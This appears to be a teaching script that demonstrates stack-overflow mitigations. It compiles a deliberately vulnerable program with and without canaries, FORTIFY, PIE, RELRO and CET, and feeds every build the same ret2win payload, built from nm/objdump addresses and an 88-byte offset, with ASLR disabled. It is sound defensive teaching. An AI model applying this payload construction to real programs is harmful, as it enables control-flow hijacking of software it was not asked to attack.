#!/usr/bin/env bash
# harden_rop.sh — M16.3 mini-project driver: same overflow, three builds, three outcomes.
#
# ETHICAL FRAME (Bolum 12): defensive demonstration. Shows how each mitigation layer turns a
# working ret2win into a failed attack.
#
# Outcomes:
#   VULN     : payload overwrites saved RIP with &win -> "HIJACKED"        (attack works)
#   HARDENED : canary between buf and RIP -> "*** stack smashing detected ***" abort 134
#   FIXED    : bounded read -> overflow impossible -> "returned normally"  (bug gone)
#
# Usage: ./harden_rop.sh            (expects harden_target.c beside it)
set -uo pipefail
here="$(cd "$(dirname "$0")" && pwd)"
src="$here/harden_target.c"
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT

echo "== building four variants =="
gcc -fno-stack-protector -no-pie -O0 -w                       "$src" -o "$tmp/vuln"
# Canary in isolation (no FORTIFY, no PIE): the overflow smashes the canary and the
# epilogue's __stack_chk_fail aborts BEFORE ret -> "stack smashing detected".
gcc -fstack-protector-strong -no-pie -O0 -w                   "$src" -o "$tmp/canary"
# Full hardening: FORTIFY's __read_chk catches the over-long read at the call site,
# plus PIE + full RELRO + CET IBT (endbr64) -> "buffer overflow detected".
gcc -fstack-protector-strong -pie -fPIE -O1 -D_FORTIFY_SOURCE=2 \
    -Wl,-z,relro,-z,now -fcf-protection -w                    "$src" -o "$tmp/hardened"
gcc -DSAFE -fstack-protector-strong -pie -fPIE -O1 -w         "$src" -o "$tmp/fixed"

# Offset 88 (buf at [rbp-0x50] -> 80 + 8 saved RBP). Same payload for all three; only
# the vuln build's fixed addresses are used (hardened/fixed reject the overflow anyway).
# Written to a file once so a mitigation abort does not break a live pipe (clean output).
win=$(nm "$tmp/vuln" | awk '$3=="win"{print "0x"$1}')
ret=$(objdump -d -M intel "$tmp/vuln" | awk '/:\s+c3\s+ret/{gsub(/:/,"",$1);print "0x"$1;exit}')
python3 -c "import sys,struct;open('$tmp/payload','wb').write(b'A'*88+struct.pack('<Q',$ret)+struct.pack('<Q',$win))"
arch="$(uname -m)"

echo; echo "== VULN (no mitigations) =="
setarch "$arch" -R "$tmp/vuln"     < "$tmp/payload"; echo "   -> exit=$?"

echo; echo "== CANARY only (-fstack-protector-strong) =="
setarch "$arch" -R "$tmp/canary"   < "$tmp/payload"; echo "   -> exit=$?"

echo; echo "== HARDENED (FORTIFY + PIE + RELRO + CET) =="
setarch "$arch" -R "$tmp/hardened" < "$tmp/payload"; echo "   -> exit=$?"

echo; echo "== FIXED (-DSAFE bounded read) =="
setarch "$arch" -R "$tmp/fixed"    < "$tmp/payload"; echo "   -> exit=$?"

echo; echo "== checksec matrix (readelf) =="
for v in vuln canary hardened fixed; do
    printf '%-9s ' "$v"
    canary=$(objdump -d "$tmp/$v" 2>/dev/null | grep -q __stack_chk_fail && echo canary || echo -)
    pie=$(readelf -hW "$tmp/$v" | grep -q 'DYN' && echo PIE || echo no-pie)
    relro=$(readelf -lW "$tmp/$v" | grep -q 'GNU_RELRO' && echo relro || echo -)
    now=$(readelf -dW "$tmp/$v" 2>/dev/null | grep -q 'BIND_NOW\|FLAGS_1.*NOW' && echo bind-now || echo lazy)
    echo "$canary $pie $relro $now"
done
